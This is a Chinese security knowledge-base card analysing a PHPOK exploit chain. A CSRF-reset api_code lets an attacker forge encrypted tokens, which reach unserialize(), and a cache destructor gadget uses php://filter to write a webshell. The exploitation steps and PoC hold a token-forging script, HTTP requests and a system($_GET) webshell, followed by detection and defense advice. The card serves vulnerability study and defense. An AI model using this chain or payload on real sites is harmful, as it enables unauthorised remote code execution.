---
id: web-php-deserialization-phpok-api-code-csrf-token-forgery-cache-destruct-webshell
title: PHPOK 组合拳：后台 api_code 无 CSRF 被改成已知值，伪造加密 token 触发 token_lib 反序列化，cache::__destruct 经 php://filter 写 webshell
type: scenario
domain: web
path: web/php/deserialization
technique: csrf-secret-reset-token-forgery-destruct-cache-file-write
tags:
- web
- php
- phpok
- deserialization
- csrf
- token-forgery
- destruct
- file-write
- filter-chain
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1009
  verified_at: '2026-11-22T22:59:38+08:00'
  notes: 已对照原文全文与图01-10核对：cache::save/__destruct 的 file_put_contents(folder.$id.".php", "<?php exit();?>".serialize()) 代码（原文）、token_lib decode 的 unserialize 与 encode 算法、图03 的 keyid($this->site[api_code])、图04 后台保存 api_code=123456 无 CSRF token、图06 token 生成、图08 naiquan.php 落地、图09 文件内容（脏字节+<?php system($_GET["shell"]);?>）、图10 访问回显 uid=1000(www) 均一致；X-Powered-By PHP/7.4.0 与卡内 PHP/7.4 相符。原文只说最新版、无版本号，affected_versions 留空正确。未验证点：未搭建 PHPOK 复现；CSRF 请求只核对到抓包无 token 字段。与 thinkphp6 cachestore、通达 OA 等卡入口/gadget 不同，独立保留。
url: /docs/web/php/deserialization/web-php-deserialization-phpok-api-code-csrf-token-forgery-cache-destruct-webshell/
draft: false
kb_aliases:
- PHPOK getshell
- api_code 修改 getshell
- token_lib 反序列化
- cache __destruct 写 shell
- php://filter strip_tags base64-decode 写马
---

## 一句话结论

PHPOK 企业站后台保存站点信息（含 `api_code`）的请求没有 CSRF 防护，攻击者诱导管理员把 `api_code` 改成已知值后，`token_lib` 加密 token 的密钥完全可预测，即可把任意序列化对象按 `encode()` 逻辑加密后提交给带 `token` 参数的接口；`decode()` 解密校验通过后直接 `unserialize()`，反序列化出的 `cache` 对象在 `__destruct` 中调用 `save()`，其 `folder` 属性可控，用 `php://filter/write=string.strip_tags|convert.base64-decode` 把固定 `<?php exit();?>` 前缀从写入流中剥掉并还原 base64 载荷，最终向 Web 目录写入可执行 webshell。

## 原理

- **密钥来自后台可改配置**：`token_lib::keyid()` 把传入字符串转成 `strtolower(md5($keyid))`，再由其前后 16 位派生 `keya`/`keyb`。全局搜索 `->keyid(` 可定位到 `$this->lib('token')->keyid($this->site['api_code'])`，即 token 加解密密钥由站点配置 `api_code` 决定，而 `api_code` 只能通过后台“站点信息”设置。
- **token 的加密/签名可完全复现**：`encode()` 公开在类中实现——`$string = serialize($value)`；前置 10 位过期时间戳与 16 位 `md5($string.$keyb)` 校验；随机取 6 字节 `keyc`；用 `keya.md5($keya.$keyc)` 作 RC4 式 `core()` 的密钥流加密；输出 `keyc + base64(密文)`。知道 `api_code` 就能为任意对象生成能通过 `decode()` 全部校验的 token。
- **CSRF 把密钥变成攻击者已知值**：后台修改 `api_code` 的功能点未做 CSRF 防护（保存请求中无 token 校验，可直接重放/跨站提交），攻击者诱导管理员触发后即可把密钥重置为 `123456` 这类已知值——加密/签名保护因此失效。这与“硬编码密钥”结果相同，但成因是“配置项无 CSRF 且被用作密钥”。
- **反序列化入口**：`token_lib::decode($string)` 先 `str_replace(' ','+')`，取前 `keyc_length`(6) 字符作 `keyc`，`base64_decode` 剩余部分，用同样的 `core()` 解密，检查前 10 位时间（`substr($rs,0,10) - $this->time > 0`）与 10–26 位的 `md5(substr($rs,26).$keyb)` 前 16 位后，把 `substr($rs,26)` 交给 `unserialize()`。`api.php?c=index&f=phpok&token=<payload>` 等接口会调用该解密逻辑。
- **析构 gadget 完成写文件**：`framework/engine/cache.php` 的 `cache::__destruct()` 调用 `save($this->key_id, $this->key_list)`；`save()` 先 `serialize($content)`，再执行 `file_put_contents($this->folder.$id.".php", '<?php exit();?>'.$content)`。`key_id`、`key_list`、`folder` 三个属性都由反序列化数据控制，直接给攻击者一个“可控路径 + 可控内容”的文件写入。
- **死亡前缀被过滤器消解**：直接写文件时 `<?php exit();?>` 会阻止后续代码执行；把 `folder` 设为 `php://filter/write=string.strip_tags|convert.base64-decode/resource=`，`file_put_contents` 在落盘前先经写入侧过滤器：`string.strip_tags` 把 `<?php exit();?>` 这段“XML 标签”剥离，`convert.base64-decode` 把 `key_list` 中 `'a'.base64_encode(webshell)` 组成的序列化内容解码成 PHP 代码（`a` 用于对齐 base64 分组），最终落盘文件是不含 `exit()` 的可执行 webshell。
- **成立链条**：CSRF 重置密钥 → 密钥可预测 → 伪造 token → 解密通过 → 反序列化 → `__destruct` → 过滤器写入 webshell。任一环依赖应用把“可改配置当作密钥”且对用户数据执行 `unserialize()`。

## 触发条件

- 目标为 PHPOK 企业站系统（原文为当时最新版），存在 `token_lib` 加解密与 `cache::__destruct` 写缓存逻辑。
- 后台“站点信息”保存 `api_code` 的请求没有 CSRF token 校验，攻击者可诱导已登录管理员提交。
- 目标 PHP 支持 `php://filter` 写入侧过滤器（原文环境 PHP/7.4，`string.strip_tags` 可用）；Web 进程对站点目录可写。
- 攻击者可访问带 `token` 参数的接口（如 `api.php?c=index&f=phpok&token=`）触发 `decode()`。

## 利用步骤

1. 抓取后台“站点信息”保存请求，确认 `api_code` 参数无 CSRF 防护；构造 CSRF 页面让管理员提交 `api_code=123456`（或任意已知值）。
2. 用与 `token_lib` 相同的 `keyid/config/encode/core` 逻辑写脚本：构造 `cache` 对象（`key_id='naiquan'`、`key_list='a'.base64_encode('<?php system($_GET["shell"]);?>')`、`folder='php://filter/write=string.strip_tags|convert.base64-decode/resource='`），`keyid('123456')` 后 `encode(serialize(new cache))` 得到 token。
3. 将 token 作为 `token` 参数请求 `api.php?c=index&f=phpok&token=<payload>`；服务端 `decode()` 解密、校验时间与 md5 后 `unserialize()`。
4. 脚本结束触发 `cache::__destruct()` → `save()` → `file_put_contents('php://filter/.../resource=naiquan.php', '<?php exit();?>'.serialize($key_list))`，过滤器剥离前缀并解码出 PHP 代码，落盘 `naiquan.php`。
5. 访问 `/naiquan.php?shell=id`，原文回显 `uid=1000(www) gid=1000(www) groups=1000(www)`，getshell 完成。

## PoC

伪造 token 的核心脚本（与 `token_lib` 的 `keyid/config/encode/core` 保持一致）：

```php
class cache {
    protected $key_id = 'naiquan';
    protected $key_list; // = 'a'.base64_encode('<?php system($_GET["shell"]);?>')
    protected $folder = 'php://filter/write=string.strip_tags|convert.base64-decode/resource=';
}
// token: keyid = strtolower(md5('123456')); keya = md5(substr(keyid,0,16));
//        keyb = md5(substr(keyid,16,16)); keyc = 6 位随机;
//        data = sprintf('%010d', time()+expiry).substr(md5($serialized.$keyb),0,16).$serialized;
//        token = keyc . base64_encode(core(data, keya.md5(keya.keyc)));
echo $token->encode(serialize(new cache));
```

```http
GET /api.php?c=index&f=phpok&token=<encode 生成的 token> HTTP/1.1
Host: target
```

```text
# 触发生成的 webshell 文件内容（前缀脏字节来自 phpexit 与对齐字符）：
...<?php system($_GET["shell"]);?>
```

```http
GET /naiquan.php?shell=id HTTP/1.1
Host: target

HTTP/1.1 200 OK

uid=1000(www) gid=1000(www) groups=1000(www)
```

## 变体与关联

- 变体：`api_code` 若是默认值、弱随机或可预测（后台“随机生成”实现不佳），无需 CSRF 即可直接伪造 token。
- 变体：若 `decode()` 省略时间/md5 校验，或 `keyc_length` 处理不当，可进一步简化 payload 构造。
- 写文件细节：死亡前缀 `<?php exit();?>` 的多种过滤器绕过矩阵见 [[web-php-rce-put-contents-exit-prefix-base64-decode-webshell]] 与 [[web-php-rce-put-contents-exit-prefix-filter-matrix-alternatives]]；本链使用 `string.strip_tags|convert.base64-decode` 组合。
- 同族 gadget：[[web-php-deserialization-thinkphp6-cachestore-file-set-filter-base64-webshell]]（框架缓存 `__destruct` → `File::set` → `php://filter` 写 shell，入口与框架不同、原理同属“缓存写文件 gadget + 过滤器绕死亡前缀”）。
- 同族入口：[[web-php-deserialization-tongda-oa-yii2-csrf-cookie-batchqueryresult-rce]]（硬编码密钥伪造签名反序列化 cookie）；本卡的区别是密钥不是硬编码，而是“无 CSRF 的后台配置项被重置为已知值”。
- 通用 CSRF：[[web-generic-csrf-missing-token-state-changing-endpoint]]。

## 检测与防御

- 防御：所有后台设置（尤其密钥、API 验证串）加 CSRF token 与二次认证；不要把可被后台修改的配置直接当作加解密密钥，密钥应由服务端随机生成并保存在代码/密钥管理系统中。
- 防御：不要对客户端提交的 token/密文解出结果执行 `unserialize()`；改用 JSON 等无对象语义格式，并对内容做结构白名单校验。
- 防御：`file_put_contents` 目标路径禁止用户可控的 `php://` 协议前缀，路径做 `basename`/白名单；避免 `__destruct` 中带可控路径的写操作。
- 检测：`api_code` 等密钥项被修改；请求带超长 `token`（`keyc+base64(密文)` 形态）访问 `api.php`；参数/文件名出现 `php://filter`。
- 检测：站点目录新出现 `.php` 文件，内容前缀为乱码字节（`phpexit` 等解码残留）后跟 `<?php`；Web 日志中出现对可疑随机命名 `.php` 的访问。
